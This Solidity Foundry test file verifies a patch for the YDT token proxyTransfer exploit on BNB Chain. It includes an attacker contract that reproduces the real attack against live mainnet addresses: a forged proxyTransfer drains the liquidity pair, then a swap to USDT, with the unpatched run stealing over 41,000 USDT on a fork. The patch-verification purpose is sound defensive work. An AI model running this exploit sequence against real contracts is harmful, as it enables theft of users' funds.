// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the YDT token (May 2025) proxyTransfer exploit.
//
// The fix (patch/fix.diff): YDTMainContract.proxyTransfer() checks that msg.sender is
// one of the five sub-modules, instead of checking the caller-supplied `callerModule`
// argument. The 4-argument signature is kept so the deployed modules (which call
// proxyTransfer(..., address(this))) keep working. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-05-YDTtoken_exp --match-path test/YDTtoken_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IYDT is IERC20Like {
    function proxyTransfer(address sender, address recipient, uint256 amount, address callerModule) external;
    function getAddressA() external view returns (address);
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant YDT = 0x3612e4Cb34617bCac849Add27366D8D85C102eFd;
address constant TAXMODULE = 0x013E29791A23020cF0621AeCe8649c38DaAE96f0;
address constant PAIR = 0xFd13B6E1d07bAd77Dd248780d0c3d30859585242;
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

/// The DeFiHackLabs attack from test/YDTtoken_exp.sol (ContractTest.testExploit),
/// moved into its own contract so it can run against both versions.
contract YDTAttacker {
    function run() external {
        uint256 amount = IERC20Like(YDT).balanceOf(PAIR);
        address(YDT).call(
            abi.encodeWithSelector(bytes4(0xec22f4c7), PAIR, address(this), amount - 1000 * 1e6, TAXMODULE)
        );
        address(PAIR).call(abi.encodeWithSelector(bytes4(0xfff6cae9)));
        address[] memory path = new address[](2);
        path[0] = YDT;
        path[1] = USDT;
        IERC20Like(YDT).approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IERC20Like(YDT).balanceOf(address(this)) / 10, 0, path, address(this), block.timestamp + 200
        );
    }
}

contract YDTtokenPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x3612e4cb34617bcac849add27366d8d85c102efd.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 50273545);
        vm.label(YDT, "YDT");
        vm.label(PAIR, "YDT/USDT Pair");
        vm.label(TAXMODULE, "TaxModule");
    }

    function _applyPatch() internal {
        vm.etch(YDT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token lets anyone drain the pair (same attack, same fork block).
    function test_vulnerable_pairDrained() public {
        uint256 pairUsdtBefore = IERC20Like(USDT).balanceOf(PAIR);
        YDTAttacker attacker = new YDTAttacker();
        attacker.run();
        uint256 stolen = IERC20Like(USDT).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", IERC20Like(USDT).balanceOf(PAIR), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", stolen, 18);
        assertGt(stolen, 41_000 ether, "vulnerable pair should be drained");
    }

    /// The patched token: the forged proxyTransfer reverts, the attack's swap has nothing
    /// to sell, and the pair keeps its YDT and USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairYdtBefore = IERC20Like(YDT).balanceOf(PAIR);
        uint256 pairUsdtBefore = IERC20Like(USDT).balanceOf(PAIR);
        YDTAttacker attacker = new YDTAttacker();

        // The step the fix stops, on its own: an outsider naming the tax module is refused.
        vm.expectRevert(bytes("Only sub-modules allowed"));
        IYDT(YDT).proxyTransfer(PAIR, address(this), pairYdtBefore - 1000 * 1e6, TAXMODULE);

        // The full attack: its low-level proxyTransfer call fails silently, so the attacker
        // holds no YDT and the router swap of 0 YDT reverts.
        vm.expectRevert(bytes("PancakeLibrary: INSUFFICIENT_INPUT_AMOUNT"));
        attacker.run();

        emit log_named_decimal_uint("patched: pair YDT", IERC20Like(YDT).balanceOf(PAIR), 6);
        emit log_named_decimal_uint("patched: pair USDT", IERC20Like(USDT).balanceOf(PAIR), 18);
        assertEq(IERC20Like(YDT).balanceOf(PAIR), pairYdtBefore, "pair keeps its YDT");
        assertEq(IERC20Like(USDT).balanceOf(PAIR), pairUsdtBefore, "pair keeps its USDT");
        assertEq(IERC20Like(USDT).balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(IERC20Like(YDT).balanceOf(address(attacker)), 0, "attacker gets no YDT");
    }

    /// The patch keeps the modules working: an honest sell still pays the 10% sell tax,
    /// which the TaxModule moves with proxyTransfer(..., address(this)) as msg.sender.
    function test_patched_sellTaxStillCollectedByModule() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 sellAmount = 10_000 * 1e6; // 10,000 YDT
        deal(YDT, alice, sellAmount); // balance storage only; she then sells through the router

        address treasury = IYDT(YDT).getAddressA();
        uint256 treasuryBefore = IERC20Like(YDT).balanceOf(treasury);
        uint256 pairYdtBefore = IERC20Like(YDT).balanceOf(PAIR);

        address[] memory path = new address[](2);
        path[0] = YDT;
        path[1] = USDT;
        vm.startPrank(alice);
        IERC20Like(YDT).approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(sellAmount, 0, path, alice, block.timestamp + 200);
        vm.stopPrank();

        uint256 tax = IERC20Like(YDT).balanceOf(treasury) - treasuryBefore;
        emit log_named_decimal_uint("patched: sell tax to addressA (YDT)", tax, 6);
        emit log_named_decimal_uint("patched: alice USDT received", IERC20Like(USDT).balanceOf(alice), 18);
        assertEq(tax, sellAmount / 10, "TaxModule's proxyTransfer still moves the 10% tax");
        assertEq(IERC20Like(YDT).balanceOf(PAIR) - pairYdtBefore, sellAmount - sellAmount / 10, "pair receives 90%");
        assertGt(IERC20Like(USDT).balanceOf(alice), 0, "alice receives USDT");
        assertEq(IERC20Like(YDT).balanceOf(alice), 0, "alice sold everything");
    }
}
